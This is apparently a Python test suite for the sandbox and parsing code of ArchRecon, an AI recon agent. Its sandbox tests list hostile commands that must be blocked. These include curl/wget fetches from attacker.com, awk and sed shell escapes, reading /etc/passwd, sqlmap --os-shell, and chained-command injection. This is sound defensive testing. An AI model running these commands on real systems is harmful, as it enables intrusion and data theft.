"""
Test Suite for ArchRecon [P0] Critical Vulnerability Remediations
Covers:
  - P0-1: Strict shell sandbox preventing Self-RCE (python/curl/wget/awk/sed blocks)
  - P0-2: MemoryStore search attribute fix and query_memory dispatch
  - P0-3: Nested JSON extraction in AgentBrain._extract_final_report
  - P0-4: Safe tool output JSON serialization and loop circuit breaker
"""

import os
import json
import unittest
import tempfile
import shutil
from pathlib import Path

from ai.agent_tools import _is_safe_command, run_shell_command, query_memory
from ai.memory_store import MemoryStore
from ai.agent_loop import AgentBrain
from ai.sandbox_executor import get_execution_mode, execute_command


class TestP0Fixes(unittest.TestCase):
    def setUp(self):
        self.temp_dir = Path(tempfile.mkdtemp())
        self.db_path = self.temp_dir / "test_memory.db"
        self.memory = MemoryStore(self.db_path)
        self._orig_mode = os.environ.get("ARCHRECON_EXECUTION_MODE")
        os.environ["ARCHRECON_EXECUTION_MODE"] = "safe"

    def tearDown(self):
        shutil.rmtree(self.temp_dir, ignore_errors=True)
        if self._orig_mode is not None:
            os.environ["ARCHRECON_EXECUTION_MODE"] = self._orig_mode
        else:
            os.environ.pop("ARCHRECON_EXECUTION_MODE", None)

    # -------------------------------------------------------------------------
    # P0-1 Tests: Shell Execution Sandbox & Self-RCE Prevention
    # -------------------------------------------------------------------------
    def test_p0_1_blocks_python_code_execution(self):
        """Verify python/python3 execution is completely blocked."""
        cmds = [
            'python -c "import os; os.system(\'id\')"',
            'python3 -c "import sys; sys.exit(1)"',
            'python script.py',
            'python3.11 -c "print(1)"',
        ]
        for cmd in cmds:
            safe, reason = _is_safe_command(cmd)
            self.assertFalse(safe, f"Command '{cmd}' should be blocked!")
            res = run_shell_command(cmd)
            self.assertEqual(res["status"], "blocked")

    def test_p0_1_blocks_interpreters_and_file_writers(self):
        """Verify curl, wget, awk, sed, and jq are blocked."""
        prohibited_cmds = [
            'curl -s http://attacker.com/evil',
            'curl -s -o /tmp/evil http://example.com',
            'wget http://attacker.com/payload',
            'awk "BEGIN {system(\\"id\\")}"',
            'sed "e /bin/sh"',
            'jq . /etc/passwd',
            'sqlmap -u "http://target.com" --os-shell',
        ]
        for cmd in prohibited_cmds:
            safe, reason = _is_safe_command(cmd)
            self.assertFalse(safe, f"Prohibited command '{cmd}' was not blocked! Reason: {reason}")
            res = run_shell_command(cmd)
            self.assertEqual(res["status"], "blocked")

    def test_p0_1_blocks_shell_chaining_and_subshells(self):
        """Verify metacharacters, subshells, pipes, and chaining are blocked."""
        dangerous_cmds = [
            'subfinder -d example.com; id',
            'subfinder -d example.com && whoami',
            'httpx -u https://example.com | grep api',
            'subfinder -d example.com `id`',
            'subfinder -d example.com $(id)',
            'subfinder -d example.com > /tmp/out',
            'nmap --script default example.com',
            'httpx -u https://example.com -o /tmp/file',
            'subfinder -d ../../etc/passwd',
        ]
        for cmd in dangerous_cmds:
            safe, reason = _is_safe_command(cmd)
            self.assertFalse(safe, f"Dangerous command '{cmd}' should be blocked! Reason: {reason}")
            res = run_shell_command(cmd)
            self.assertEqual(res["status"], "blocked")

    def test_p0_1_allows_benign_read_only_recon_tools(self):
        """Verify approved recon binaries with safe arguments pass."""
        safe_cmds = [
            'subfinder -d example.com -silent',
            'httpx -u https://example.com -silent -json',
            'wafw00f https://example.com',
            'whois example.com',
            'dig example.com A',
        ]
        for cmd in safe_cmds:
            safe, reason = _is_safe_command(cmd)
            self.assertTrue(safe, f"Safe command '{cmd}' was unexpectedly blocked: {reason}")

    # -------------------------------------------------------------------------
    # P0-2 Tests: MemoryStore Attribute Hallucination & Query Memory Fix
    # -------------------------------------------------------------------------
    def test_p0_2_memory_store_has_search_alias(self):
        """Verify MemoryStore supports both search and search_intel methods."""
        # Insert test intel
        self.memory.store_asset_intel(
            target_url="https://api.test.com",
            root_domain="test.com",
            program_handle="test_prog",
            summary="Spring Boot actuator endpoint exposed",
            endpoints=["/actuator/health", "/api/v1/users"]
        )

        # Call search_intel
        res_intel = self.memory.search_intel("actuator")
        self.assertIsInstance(res_intel, list)
        self.assertGreater(len(res_intel), 0)

        # Call search (alias)
        res_search = self.memory.search("actuator")
        self.assertIsInstance(res_search, list)
        self.assertEqual(len(res_intel), len(res_search))

    def test_p0_2_query_memory_dispatches_cleanly(self):
        """Verify query_memory tool does not throw AttributeError and returns results."""
        self.memory.store_asset_intel(
            target_url="https://graphql.test.com",
            root_domain="test.com",
            program_handle="test_prog",
            summary="GraphQL introspection enabled with BOLA risk",
        )
        res = query_memory(
            program_handle="test_prog",
            db_path=str(self.db_path),
            query="GraphQL"
        )
        self.assertEqual(res["status"], "ok")
        self.assertGreater(res["count"], 0)
        self.assertEqual(res["results"][0]["target_url"], "https://graphql.test.com")

    # -------------------------------------------------------------------------
    # P0-3 Tests: Nested JSON Parsing in Agent Brain
    # -------------------------------------------------------------------------
    def test_p0_3_extracts_nested_final_report_from_markdown(self):
        """Verify deeply nested JSON inside markdown code blocks parses properly."""
        brain = AgentBrain()
        llm_response = '''
Here is the final assessment after multi-step validation:

```json
{
  "FINAL_REPORT": {
    "verdict": "CRITICAL",
    "summary": "Confirmed SQL injection in internal query endpoint.",
    "attack_chain": ["Discovered /api/v2", "Tested param id", "Extracted DB version"],
    "vulnerabilities": [
      {
        "type": "SQLi",
        "url": "https://target.com/api/v2/items?id=1",
        "evidence": "PostgreSQL 14.2 error",
        "metadata": {"depth": 3, "verified": true}
      }
    ],
    "recommended_bounty_report_title": "Critical SQL Injection in Items API",
    "confidence": 0.95
  }
}
```

Please triage immediately.
'''
        report = brain._extract_final_report(llm_response)
        self.assertIsNotNone(report, "Nested FINAL_REPORT should be successfully extracted!")
        self.assertEqual(report["verdict"], "CRITICAL")
        self.assertEqual(len(report["vulnerabilities"]), 1)
        self.assertEqual(report["vulnerabilities"][0]["type"], "SQLi")
        self.assertEqual(report["confidence"], 0.95)

    def test_p0_3_extracts_nested_final_report_raw_json_with_prose(self):
        """Verify nested JSON with conversational text before and after parses properly."""
        brain = AgentBrain()
        llm_response = '''
Analysis conclusion:
{"FINAL_REPORT": {"verdict": "HIGH", "summary": "IDOR exposed user accounts", "vulnerabilities": [{"type": "IDOR", "sub": {"user_id": 100}}]}}
End of report.
'''
        report = brain._extract_final_report(llm_response)
        self.assertIsNotNone(report)
        self.assertEqual(report["verdict"], "HIGH")
        self.assertEqual(report["vulnerabilities"][0]["sub"]["user_id"], 100)

    # -------------------------------------------------------------------------
    # P0-4 Tests: Safe JSON Serialization & Circuit Breaker Loop Prevention
    # -------------------------------------------------------------------------
    def test_p0_4_safe_serialization_preserves_valid_json(self):
        """Verify large tool outputs are truncated inside fields and remain valid JSON."""
        brain = AgentBrain()
        huge_stdout = "A" * 12000
        tool_result = {
            "tool": "run_shell_command",
            "status": "ok",
            "stdout": huge_stdout,
            "stderr": "warning log"
        }
        serialized = brain._safe_serialize_tool_output(tool_result, max_len=4000)
        self.assertLessEqual(len(serialized), 4500)
        # Must be syntactically valid JSON
        parsed = json.loads(serialized)
        self.assertIn("tool", parsed)
        self.assertIn("stdout", parsed)
        self.assertTrue("[OUTPUT TRUNCATED" in parsed["stdout"] or "warning" in parsed)

    # -------------------------------------------------------------------------
    # Unrestricted Host & Sandbox Architecture Tests
    # -------------------------------------------------------------------------
    def test_unrestricted_execution_allows_arbitrary_shell_and_python(self):
        """Verify unrestricted mode allows arbitrary python and shell commands."""
        os.environ["ARCHRECON_EXECUTION_MODE"] = "unrestricted"
        res = run_shell_command('python -c "print(40 + 2)"')
        self.assertEqual(res["status"], "ok")
        self.assertIn("42", res["stdout"])
        self.assertEqual(res["environment"], "host_unrestricted")

    def test_execution_mode_resolution(self):
        """Verify get_execution_mode correctly resolves environment overrides."""
        os.environ["ARCHRECON_EXECUTION_MODE"] = "safe"
        self.assertEqual(get_execution_mode(), "safe")
        os.environ["ARCHRECON_EXECUTION_MODE"] = "unrestricted"
        self.assertEqual(get_execution_mode(), "unrestricted")
        os.environ["ARCHRECON_EXECUTION_MODE"] = "bwrap"
        self.assertEqual(get_execution_mode(), "bwrap")


if __name__ == "__main__":
    unittest.main()

